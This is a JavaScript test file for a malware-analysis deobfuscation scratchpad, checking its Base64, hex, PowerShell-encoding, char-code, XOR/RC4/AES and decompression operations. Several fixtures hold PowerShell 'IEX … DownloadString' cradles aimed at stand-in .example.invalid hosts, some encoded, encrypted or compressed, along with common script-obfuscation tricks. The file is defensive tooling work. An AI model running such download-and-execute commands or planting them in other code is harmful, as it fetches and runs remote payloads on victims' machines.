'use strict';
// scratch-ops.test.js — every operation of the scratchpad
// (src/scratch-ops.js): round trips, the tolerant inputs analysts paste,
// bad input that must fail with a message a person can act on, and big
// inputs.

const test = require('node:test');
const assert = require('node:assert/strict');
const crypto = require('node:crypto');
const { loadScratch } = require('../helpers/scratch-modules.js');

const { ScratchOps: O, ScratchRecipe: R } = loadScratch();

const T = (s) => O.text(s);
const B = (u8) => O.bytes(Uint8Array.from(u8));
const enc = (s) => Uint8Array.from(Buffer.from(s, 'utf8'));
const toHex = (u8) => Buffer.from(u8).toString('hex');

async function run(op, value, params) {
  return R.runStep({ op, params: O.defaults(O.BY_ID.get(op), params), enabled: true, scope: null, edit: null }, value);
}
async function runText(op, value, params) { return O.asText(await run(op, value, params)); }
async function fails(op, value, params, re) {
  await assert.rejects(() => run(op, value, params), (e) => {
    assert.ok(e instanceof O.OpError, 'an OpError, not ' + e);
    assert.ok(!e.needs, op + ': a failure, not a parameter it needs: ' + e.message);
    if (re) assert.match(e.message, re);
    return true;
  });
}
// The step lacks parameter `param`: `needs`, not a failure.
async function needs(op, value, params, param, re) {
  await assert.rejects(() => run(op, value, params), (e) => {
    assert.ok(e instanceof O.OpError, 'an OpError, not ' + e);
    assert.equal(e.needs, true, op + ': ' + e.message);
    assert.equal(e.param, param, op);
    assert.ok(O.BY_ID.get(op).params.some(p => p.key === param), op + ' has no parameter ' + param);
    if (re) assert.match(e.message, re);
    return true;
  });
}

test('every operation has an id, a label, a group, an input kind and a run function', () => {
  const ids = new Set();
  for (const op of O.OPS) {
    assert.ok(op.id && !ids.has(op.id), op.id);
    ids.add(op.id);
    assert.ok(op.label && op.group, op.id);
    assert.ok(['text', 'bytes', 'value'].includes(op.input), op.id);
    assert.equal(typeof op.run, 'function', op.id);
    for (const p of op.params) assert.ok(p.key && ['text', 'select', 'number', 'check'].includes(p.type), op.id + '.' + p.key);
  }
});

// ── An empty required parameter ─────────────────────────────────────────

// For each operation with a text parameter that is empty by default: an
// input it works on once that parameter is filled in. An operation that
// gains such a parameter has to be listed here.
const NEEDS_INPUT = {
  'unwrap-call': () => T('x = StrReverse("cba")'),
  'replace': () => T('abc'),
  'remove-chars': () => T('a^b'),
  'split-join': () => T('a,b'),
  'slice': () => T('a\nb'),
  'extract': () => T('x = "QUJDREVGR0hJSktMTU5PUA=="'),
  'xor': () => B([1, 2, 3, 4]),
  'rc4': () => B([1, 2, 3, 4]),
  'aes-decrypt': () => B(new Uint8Array(32)),
};

test('with its defaults, every operation either runs or needs one of its empty text parameters', async () => {
  const listed = [];
  for (const op of O.OPS) {
    if (op.hidden) continue;
    const empty = op.params.filter(p => p.type === 'text' && !p.hidden && p.value === '').map(p => p.key);
    if (!empty.length) continue;
    listed.push(op.id);
    assert.ok(NEEDS_INPUT[op.id], op.id + ' has an empty text parameter: give it an input in NEEDS_INPUT');
    try {
      await run(op.id, NEEDS_INPUT[op.id]());
    } catch (e) {
      assert.ok(e instanceof O.OpError, op.id + ': ' + e);
      assert.equal(e.needs, true, op.id + ' failed with its defaults: ' + e.message);
      assert.ok(empty.includes(e.param), op.id + ' needs ' + e.param + ', which is not one of ' + empty);
      assert.match(e.message, /^Needs .+\.$/);
    }
  }
  assert.deepEqual(listed.sort(), Object.keys(NEEDS_INPUT).sort());
});

test('the empty required parameters, operation by operation', async () => {
  // With their defaults.
  await needs('xor', B([1, 2]), {}, 'key', /^Needs a key\.$/);
  await needs('rc4', B([1, 2]), {}, 'key', /^Needs a key\.$/);
  await needs('aes-decrypt', B(new Uint8Array(32)), {}, 'key', /^Needs a key\.$/);
  await needs('replace', T('abc'), {}, 'find', /^Needs something to find\.$/);
  // With another choice made that asks for the field.
  await needs('extract', T('abc'), { what: 'regex' }, 'pattern', /regular expression/);
  await needs('remove-chars', T('abc'), { set: 'custom' }, 'chars', /characters to remove/);
  await needs('split-join', T('a,b'), { split: '' }, 'split', /split on/);
  const key = '00'.repeat(16);
  await needs('aes-decrypt', B(new Uint8Array(32)), { key, mode: 'ctr' }, 'iv', /IV/);
  await needs('aes-decrypt', B(new Uint8Array(32)), { key, mode: 'gcm' }, 'iv', /IV/);
  // An empty optional field runs.
  assert.equal(await runText('replace', T('abc'), { find: 'b' }), 'ac');
  assert.equal(await runText('unwrap-call', T('x = StrReverse("cba")')), 'x = "cba"');
  // Filled in but wrong is a failure, not a need.
  await fails('xor', B([1, 2]), { key: 'zz', keyFormat: 'hex' }, /not hex/);
  await fails('extract', T('abc'), { what: 'regex', pattern: '(a+)+$' }, /very long time/);
  await fails('aes-decrypt', B(new Uint8Array(32)), { key: '00' }, /./);
  // A key of spaces is a key, in text; it is not hex.
  assert.equal(toHex((await run('xor', B([0x20]), { key: ' ', keyFormat: 'text' })).bytes), '00');
  await fails('xor', B([1]), { key: '  ', keyFormat: 'hex' }, /not hex/);
});

// ── Base64 ──────────────────────────────────────────────────────────────

test('Base64: round trip of every byte value, standard and URL-safe', async () => {
  const all = Uint8Array.from({ length: 256 }, (_, i) => i);
  for (const url of [false, true]) {
    const b64 = await runText('to-base64', B(all), { url });
    assert.equal(b64, Buffer.from(all).toString(url ? 'base64url' : 'base64'));
    const back = await run('from-base64', T(b64));
    assert.equal(toHex(back.bytes), toHex(all));
  }
});

test('Base64: whitespace, line breaks and missing padding are fine', async () => {
  const b64 = Buffer.from('Hello, scratchpad!').toString('base64');
  const messy = '  ' + b64.slice(0, 10) + '\n' + b64.slice(10, 20) + '\r\n\t' + b64.slice(20).replace(/=+$/, '') + '\n';
  assert.equal(await runText('from-base64', T(messy)), 'Hello, scratchpad!');
});

test('Base64: a character that is not Base64 is named with its place; "skip" skips it', async () => {
  await fails('from-base64', T('SGVsbG8*IQ=='), {}, /"\*" at character 7/);
  assert.equal(await runText('from-base64', T('SGVs"bG8='), { ignore: true }), 'Hello');
  await fails('from-base64', T('SGVsbG8=xyz'), {}, /after its "=" padding/);
  await fails('from-base64', T('   '), {}, /no Base64/);
  await fails('from-base64', T('SGVs-G8'), { alphabet: 'std' }, /"-"/);
});

test('Base64: a dangling last character is dropped with a note', async () => {
  const r = await run('from-base64', T('SGVsbG8hQ'));
  assert.equal(O.asText(r), 'Hello!');
  assert.match(r.note, /last character/);
});

// ── Hex ─────────────────────────────────────────────────────────────────

test('hex: every notation analysts meet reads the same bytes', async () => {
  const want = '4142430a';
  for (const s of ['4142430a', '41 42 43 0A', '41:42:43:0a', '\\x41\\x42\\x43\\x0a', '0x41, 0x42, 0x43, 0xa',
    '%41%42%43%0A', '&#x41;&#x42;&#x43;&#xA;', '[byte[]](0x41,0x42,0x43,0x0a)', '@(0x41,0x42,0x43,0x0a)', '{ 0x41, 0x42, 0x43, 0x0A }']) {
    const r = await run('from-hex', T(s));
    assert.equal(toHex(r.bytes), want, s);
  }
});

test('hex: an odd run and a stray character fail and say where', async () => {
  await fails('from-hex', T('41424'), {}, /odd number of hex digits \(5\)/);
  await fails('from-hex', T('41 42 zz'), {}, /"z" at character 6/);
  const r = await run('from-hex', T('41 42 zz 43'), { ignore: true });
  assert.equal(toHex(r.bytes), '414243');
  await fails('from-hex', T(''), {}, /no hex/);
});

test('hex: to hex in each format, and back', async () => {
  const b = enc('AB\n');
  const out = {};
  for (const f of ['plain', 'spaced', 'escaped', 'csv', 'percent']) {
    out[f] = await runText('to-hex', B(b), { format: f });
    assert.equal(toHex((await run('from-hex', T(out[f]))).bytes), '41420a', f);
  }
  assert.deepEqual(out, { plain: '41420a', spaced: '41 42 0a', escaped: '\\x41\\x42\\x0a', csv: '0x41, 0x42, 0x0a', percent: '%41%42%0A' });
});

// ── UTF-16 and PowerShell ───────────────────────────────────────────────

test('PowerShell -EncodedCommand: one step each way', async () => {
  const cmd = "IEX (New-Object Net.WebClient).DownloadString('http://a.example.invalid/x')";
  const b64 = Buffer.from(cmd, 'utf16le').toString('base64');
  assert.equal(await runText('to-ps-encoded', T(cmd)), b64);
  assert.equal(await runText('from-ps-encoded', T(b64)), cmd);
  // Plain Base64 is decoded too, with a note that it is not UTF-16.
  const r = await run('from-ps-encoded', T(Buffer.from('plain old text here').toString('base64')));
  assert.match(r.note, /do not look like UTF-16LE/);
});

test('UTF-16 LE and BE round trip; a BOM is dropped; an odd byte is noted', async () => {
  for (const order of ['le', 'be']) {
    const b = await run('to-utf16', T('héllo ✓'), { order });
    assert.equal(await runText('from-utf16', b, { order }), 'héllo ✓');
  }
  assert.equal(await runText('from-utf16', B([0xFF, 0xFE, 0x41, 0, 0x42, 0])), 'AB');
  const r = await run('from-utf16', B([0x41, 0, 0x42]));
  assert.equal(O.asText(r), 'A');
  assert.match(r.note, /odd byte/);
});

test('text from bytes: UTF-8, or one character per byte that keeps the bytes', async () => {
  const bin = B([0x41, 0xFF, 0x00, 0x80]);
  const latin = await run('text-from-bytes', bin, { charset: 'latin1' });
  assert.equal(latin.latin1, true);
  // Back to bytes unchanged.
  assert.equal(toHex(O.asBytes(latin)), '41ff0080');
  const u = await run('text-from-bytes', bin, { charset: 'utf8' });
  assert.match(u.note, /not UTF-8/);
});

// ── URL, HTML, escapes, character codes ─────────────────────────────────

test('URL-decode: %XX, UTF-8 sequences, %uXXXX, and + only when asked', async () => {
  assert.equal(await runText('url-decode', T('a%20b%2Fc+d')), 'a b/c+d');
  assert.equal(await runText('url-decode', T('a%20b+c'), { plus: true }), 'a b c');
  assert.equal(await runText('url-decode', T('caf%C3%A9 %u2713')), 'café ✓');
  await fails('url-decode', T('nothing encoded'), {}, /no %XX/);
  // Bytes that are not UTF-8 come out as bytes.
  const r = await run('url-decode', T('%FF%00%41'));
  assert.equal(toHex(r.bytes), 'ff0041');
  assert.equal(await runText('url-encode', T('a b/é')), 'a%20b%2F%C3%A9');
});

test('HTML entities: decimal, hex and named', async () => {
  assert.equal(await runText('html-entities', T('&#104;&#x74;tp&colon;&#47;&#x2F;a&amp;b &lt;x&gt; &bogus; &amp')), 'http://a&b <x> &bogus; &amp');
  await fails('html-entities', T('no entities'), {}, /no HTML entities/);
});

test('character codes: VBScript, PowerShell, JavaScript, Python, AppleScript and bare lists', async () => {
  assert.equal(await runText('char-codes', T('x = Chr(104) & Chr(105) & ChrW(&H21)')), 'x = "hi!"');
  assert.equal(await runText('char-codes', T('$a = [char]73+[char]0x45+[char](88)')), '$a = "IEX"');
  assert.equal(await runText('char-codes', T('eval(String.fromCharCode(97, 108, 101, 114, 116))')), 'eval("alert")');
  assert.equal(await runText('char-codes', T("s = chr(111) + chr(115)"), { quote: "'" }), "s = 'os'");
  assert.equal(await runText('char-codes', T('(ASCII character 99) & (character id 100)'), { fold: false }), '"c" & "d"');
  assert.equal(await runText('char-codes', T('72,101,108,108,111')), 'Hello');
  assert.equal(await runText('char-codes', T('@(72, 105)')), 'Hi');
  assert.equal(await runText('char-codes', T('0x48 0x69')), 'Hi');
  assert.equal(await runText('char-codes', T('48 69'), { base: '16' }), 'Hi');
  assert.equal(await runText('char-codes', T('110 151'), { base: '8' }), 'Hi');
  // Constant arithmetic, the way droppers write it.
  assert.equal(await runText('char-codes', T('Chr(100 + 4) & Chr(&H70 Xor 25) & Chr((210 / 2) - 105 + 33)')), '"hi!"');
  assert.equal(await runText('char-codes', T('[char](0x4A -bxor 3)')), '"I"');
  // A quote character inside the literal switches the quotes.
  assert.equal(await runText('char-codes', T('Chr(34)')), "'\"'");
  // A call on a variable is left alone.
  assert.equal(await runText('char-codes', T('Chr(x) & Chr(65)')), 'Chr(x) & "A"');
  await fails('char-codes', T('no codes here'), {}, /No character codes here/);
});

test('unescape: \\x, \\u, \\u{}, octal, the short escapes and %u', async () => {
  assert.equal(await runText('unescape', T('\\x68\\u0074\\u{74}\\160\\n\\t\\\\ %u0041')), 'http\n\t\\ A');
  await fails('unescape', T('plain'), {}, /no escapes/);
});

// ── Text ────────────────────────────────────────────────────────────────

test('fold concatenation: JavaScript, PowerShell, VBScript, Python and PHP quoting', async () => {
  assert.equal(await runText('fold-concat', T('var u = "ht" + \'tp\' + "://x";'), { lang: 'js' }), 'var u = "http://x";');
  assert.equal(await runText('fold-concat', T("$c = 'Inv' + 'oke' + \"-Ex\" + 'pression'"), { lang: 'ps' }), "$c = 'Invoke-Expression'");
  // A PowerShell double-quoted string with a variable in it is not folded.
  assert.equal(await runText('fold-concat', T('$c = "a$b" + "c"'), { lang: 'ps' }), '$c = "a$b" + "c"');
  // PowerShell escapes are read and written back.
  assert.equal(await runText('fold-concat', T('"a`"b" + "c"'), { lang: 'ps' }), '"a`"bc"');
  assert.equal(await runText('fold-concat', T('x = "a""b" & "c" & _\n    "d"'), { lang: 'vbs' }), 'x = "a""bcd"');
  // A VBScript comment is not a string.
  assert.equal(await runText('fold-concat', T("' don't & \"x\"\ny = \"a\" & \"b\""), { lang: 'vbs' }), "' don't & \"x\"\ny = \"ab\"");
  assert.equal(await runText('fold-concat', T("$f = 'sys' . 'tem';"), { lang: 'php' }), "$f = 'system';");
  assert.equal(await runText('fold-concat', T('s = "a\\n" + \'b\''), { lang: 'py' }), 's = "a\\nb"');
  const r = await run('fold-concat', T('nothing to fold'), { lang: 'js' });
  assert.match(r.note, /No concatenated literals/);
  // Guessing: VBScript from `&`, PowerShell from `$var =`.
  assert.equal(await runText('fold-concat', T('Dim x\nx = "a" & "b"')), 'Dim x\nx = "ab"');
});

test('find and replace: text, ignore case, regular expression with groups, escapes', async () => {
  assert.equal(await runText('replace', T('aXbXc'), { find: 'X', with: '' }), 'abc');
  assert.equal(await runText('replace', T('aXbxc'), { find: 'x', with: '-', icase: true }), 'a-b-c');
  assert.equal(await runText('replace', T('k1=v1;k2=v2'), { find: '(\\w+)=(\\w+)', with: '$2:$1', regex: true }), 'v1:k1;v2:k2');
  assert.equal(await runText('replace', T('a;b'), { find: ';', with: '\\n' }), 'a\nb');
  await needs('replace', T('x'), { find: '' }, 'find', /something to find/);
  await fails('replace', T('x'), { find: '(a', regex: true }, /not accepted/);
  // A pattern that can backtrack without end is refused.
  await fails('replace', T('x'), { find: '(a+)+$', regex: true }, /very long time/);
});

test('remove characters: carets, backticks, both, or a set', async () => {
  assert.equal(await runText('remove-chars', T('p^o^w^e^r^s^h^e^l^l')), 'powershell');
  assert.equal(await runText('remove-chars', T('In`v`o`k`e'), { set: '`' }), 'Invoke');
  assert.equal(await runText('remove-chars', T('^a`b'), { set: '^`' }), 'ab');
  assert.equal(await runText('remove-chars', T('a#b!c'), { set: 'custom', chars: '#!' }), 'abc');
  await needs('remove-chars', T('x'), { set: 'custom', chars: '' }, 'chars', /characters to remove/);
});

test('split and join, reverse, ROT13 / Caesar / ROT47, case, whitespace', async () => {
  assert.equal(await runText('split-join', T('h,t,t,p'), { split: ',', join: '' }), 'http');
  assert.equal(await runText('split-join', T('a|b'), { split: '|', join: '\\n' }), 'a\nb');
  assert.equal(await runText('reverse', T('llehsrewop')), 'powershell');
  assert.equal(await runText('reverse', T('a\nb\nc'), { by: 'lines' }), 'c\nb\na');
  assert.equal(toHex((await run('reverse', B([1, 2, 0xFF]), { by: 'bytes' })).bytes), 'ff0201');
  assert.equal(await runText('rot', T('uggc://rknzcyr')), 'http://example');
  assert.equal(await runText('rot', T('Khoor'), { kind: 'caesar', shift: -3 }), 'Hello');
  assert.equal(await runText('rot', await run('rot', T('Hello, World!'), { kind: 'rot47' }), { kind: 'rot47' }), 'Hello, World!');
  assert.equal(await runText('case', T('AbC'), { to: 'upper' }), 'ABC');
  assert.equal(await runText('whitespace', T('  a  b \n\n c  '), { mode: 'all' }), 'abc');
  assert.equal(await runText('whitespace', T('a\n\n  \nb'), { mode: 'blank' }), 'a\nb');
  assert.equal(await runText('whitespace', T('a  \t b'), { mode: 'collapse' }), 'a b');
  assert.equal(await runText('whitespace', T('  a  '), {}), 'a');
});

test('slice: lines, characters and bytes, negative from the end', async () => {
  const s = T('one\ntwo\nthree\nfour');
  assert.equal(await runText('slice', s, { unit: 'lines', from: '2', to: '3' }), 'two\nthree');
  assert.equal(await runText('slice', s, { unit: 'lines', from: '-1', to: '' }), 'four');
  assert.equal(await runText('slice', s, { unit: 'chars', from: '4', to: '7' }), 'two');
  assert.equal(toHex((await run('slice', B([1, 2, 3, 4]), { unit: 'bytes', from: '1', to: '-1' })).bytes), '0203');
  await fails('slice', s, { unit: 'lines', from: 'x' }, /not a whole number/);
});

test('extract: Base64 runs, hex runs, quoted strings, URLs, indicators, a regex group', async () => {
  const s = 'x = "aGVsbG8gd29ybGQgZnJvbSBsb3VwZQ==" ; y = \'0x41,0x42,0x43,0x44,0x45\' ; go http://h.example.invalid/p now';
  assert.equal(await runText('extract', T(s), { what: 'base64' }), 'aGVsbG8gd29ybGQgZnJvbSBsb3VwZQ==');
  assert.equal(await runText('extract', T(s), { what: 'hex', min: 8 }), '0x41,0x42,0x43,0x44,0x45');
  assert.equal(await runText('extract', T(s), { what: 'quoted', which: 'all', min: 1 }), 'aGVsbG8gd29ybGQgZnJvbSBsb3VwZQ==\n0x41,0x42,0x43,0x44,0x45');
  assert.equal(await runText('extract', T(s), { what: 'urls', which: 'first' }), 'http://h.example.invalid/p');
  assert.equal(await runText('extract', T(s), { what: 'regex', pattern: 'y = \'([^\']+)\'' }), '0x41,0x42,0x43,0x44,0x45');
  await fails('extract', T('short'), { what: 'base64' }, /Nothing of that kind/);
  await fails('extract', T('x'), { what: 'regex', pattern: '(a+)+$' }, /very long time/);
});

// ── Crypto ──────────────────────────────────────────────────────────────

test('XOR with a key: text, hex, Base64 and decimal keys; a round trip', async () => {
  const plain = enc('attack at dawn');
  for (const [key, keyFormat] of [['k3y', 'text'], ['6b3379', 'hex'], ['azN5', 'base64'], ['107, 51, 121', 'decimal']]) {
    const x = await run('xor', B(plain), { key, keyFormat });
    assert.equal(await runText('xor', x, { key, keyFormat }), 'attack at dawn', keyFormat);
  }
  await needs('xor', B(plain), { key: '' }, 'key', /^Needs a key\.$/);
  await fails('xor', B(plain), { key: 'zz', keyFormat: 'hex' }, /key is not hex/);
  await fails('xor', B(plain), { key: '300', keyFormat: 'decimal' }, /0 to 255/);
});

test('XOR brute force: a one-byte key, and a five-byte key, ranked with previews', async () => {
  const plain = enc('IEX (New-Object Net.WebClient).DownloadString("http://update.example.invalid/s.ps1")');
  const one = plain.map(b => b ^ 0x5A);
  const r1 = await run('xor-brute', B(one));
  assert.equal(r1.info.candidates[0].keyHex, '5a');
  assert.equal(O.asText(r1), Buffer.from(plain).toString());
  const key = enc('L0up3');
  const five = plain.map((b, i) => b ^ key[i % 5]);
  const r5 = await run('xor-brute', B(five), { maxLen: '8' });
  assert.equal(r5.info.candidates[0].keyHex, Buffer.from(key).toString('hex'));
  assert.ok(r5.info.candidates.length > 1 && r5.info.candidates.every(c => typeof c.preview === 'string'));
  await fails('xor-brute', B([1]), {}, /Too little data/);
});

test('RC4 and AES (CBC, ECB, CTR, GCM) against OpenSSL', async () => {
  const plain = Buffer.from('Start-Process calc.exe; '.repeat(5));
  const rc4Key = 'secret';
  const rc4 = await run('rc4', B(plain), { key: rc4Key });
  assert.equal(await runText('rc4', rc4, { key: rc4Key }), plain.toString());
  const key = crypto.randomBytes(32), iv = crypto.randomBytes(16);
  const ct = (mode, ivv) => { const c = crypto.createCipheriv('aes-256-' + mode, key, ivv); return Buffer.concat([c.update(plain), c.final()]); };
  const p = (mode, extra) => Object.assign({ mode, key: key.toString('hex'), keyFormat: 'hex' }, extra);
  assert.equal(await runText('aes-decrypt', B(ct('cbc', iv)), p('cbc', { iv: iv.toString('base64'), ivFormat: 'base64' })), plain.toString());
  // No IV: the first block is the IV.
  const r = await run('aes-decrypt', B(Buffer.concat([iv, ct('cbc', iv)])), p('cbc'));
  assert.equal(O.asText(r), plain.toString());
  assert.match(r.note, /first 16 bytes/);
  assert.equal(await runText('aes-decrypt', B(ct('ecb', null)), p('ecb')), plain.toString());
  assert.equal(await runText('aes-decrypt', B(ct('ctr', iv)), p('ctr', { iv: iv.toString('hex') })), plain.toString());
  const nonce = crypto.randomBytes(12);
  const g = crypto.createCipheriv('aes-256-gcm', key, nonce);
  const gct = Buffer.concat([g.update(plain), g.final(), g.getAuthTag()]);
  const gr = await run('aes-decrypt', B(gct), p('gcm', { iv: nonce.toString('hex') }));
  assert.equal(O.asText(gr), plain.toString());
  assert.match(gr.note, /tag checks out/);
  // Mistakes say what is wrong.
  await fails('aes-decrypt', B(ct('cbc', iv)), p('cbc', { key: 'abcd' }), /16, 24 or 32 bytes/);
  await fails('aes-decrypt', B([1, 2, 3]), p('cbc'), /whole number of 16-byte blocks/);
  await needs('aes-decrypt', B(ct('ctr', iv)), p('ctr'), 'iv', /IV: in CTR mode/);
  await needs('aes-decrypt', B(gct), p('gcm'), 'iv', /IV: in GCM mode/);
});

// ── Compression ─────────────────────────────────────────────────────────

test('decompress: zlib, gzip and raw deflate, chosen by Auto from the first bytes', async () => {
  const zlib = require('node:zlib');
  const data = Buffer.from('Write-Host "inflated" '.repeat(20));
  for (const [name, packed] of [['zlib', zlib.deflateSync(data)], ['gzip', zlib.gzipSync(data)], ['raw deflate', zlib.deflateRawSync(data)]]) {
    const r = await run('inflate', B(packed));
    assert.equal(O.asText(r), data.toString(), name);
    assert.match(r.note, new RegExp('Read as ' + name));
  }
  await fails('inflate', B(enc('not compressed at all')), {}, /damaged/);
});

test('PowerShell compressed Base64: Base64, GZipStream or DeflateStream, text, in one step', async () => {
  const zlib = require('node:zlib');
  const cmd = 'IEX (New-Object Net.WebClient).DownloadString("http://x.example.invalid/p")';
  assert.equal(await runText('ps-compressed', T(zlib.gzipSync(Buffer.from(cmd)).toString('base64'))), cmd);
  assert.equal(await runText('ps-compressed', T(zlib.deflateRawSync(Buffer.from(cmd, 'utf16le')).toString('base64'))), cmd);
});

// ── Loupe's deobfuscators ───────────────────────────────────────────────

test('Loupe deobfuscators replace what they resolve, in place', async () => {
  const cmd = await run('deob-cmd', T('echo p^o^w^e^r^s^h^e^l^l -c x\nset a=1'));
  assert.match(O.asText(cmd), /^echo powershell -c x/);
  assert.match(cmd.note, /resolved/);
  const ps = await runText('deob-ps', T("$a='Down'+'loadString'; $b=\"Invo`k`e-Ex`pr`es`si`on\"; & $b"));
  assert.match(ps, /Invoke-Expression/);
  const none = await run('deob-bash', T('echo hello'));
  assert.equal(O.asText(none), 'echo hello');
  assert.match(none.note, /found nothing/);
});

test('decode every span in place: Loupe\'s whole decoder pass, spliced', async () => {
  const b64 = Buffer.from("IEX (New-Object Net.WebClient).DownloadString('http://a.example.invalid/p.ps1')", 'utf16le').toString('base64');
  const s = 'powershell -enc ' + b64 + '\nrem done';
  const r = await run('loupe-inplace', T(s));
  assert.match(O.asText(r), /DownloadString\('http:\/\/a\.example\.invalid\/p\.ps1'\)/);
  assert.match(O.asText(r), /rem done$/);
});

// ── Values, views, indicators ───────────────────────────────────────────

test('views: text, UTF-8 bytes shown as text, binary and UTF-16 shown as bytes', () => {
  assert.equal(O.view(T('x')).kind, 'text');
  assert.equal(O.view(B(enc('plain text'))).kind, 'text');
  assert.equal(O.view(B([0x4D, 0x5A, 0x90, 0, 3, 0, 0, 0, 4, 0, 0, 0, 0xFF, 0xFF])).kind, 'binary');
  assert.equal(O.view(B(Buffer.from('UTF-16 text here', 'utf16le'))).utf16, true);
});

test('indicators: URLs, IPs and domains of a text, nothing for plain prose', () => {
  const rows = O.indicators('get http://cdn.example.invalid/a.exe then 203.0.113.7 and mail ops@example.invalid');
  const types = rows.map(r => r.type);
  assert.ok(types.includes('url'));
  assert.ok(types.includes('ip'));
  assert.ok(rows.some(r => r.value === 'http://cdn.example.invalid/a.exe'));
  assert.equal(O.indicators('nothing to see here').length, 0);
});

test('big inputs: 5 MB through Base64, hex, XOR and replace in reasonable time', async () => {
  const big = crypto.randomBytes(5 * 1024 * 1024);
  const t0 = Date.now();
  const b64 = await run('to-base64', B(big));
  const back = await run('from-base64', b64);
  assert.equal(Buffer.compare(Buffer.from(back.bytes), big), 0);
  const hex = await run('to-hex', B(big.subarray(0, 1024 * 1024)));
  assert.equal((await run('from-hex', hex)).bytes.length, 1024 * 1024);
  const x = await run('xor', B(big), { key: 'abcd', keyFormat: 'text' });
  assert.equal(x.bytes.length, big.length);
  const txt = T('a+b '.repeat(1024 * 1024));
  assert.equal((await runText('replace', txt, { find: '+', with: '' })).length, 3 * 1024 * 1024);
  assert.ok(Date.now() - t0 < 20000, 'took ' + (Date.now() - t0) + ' ms');
});
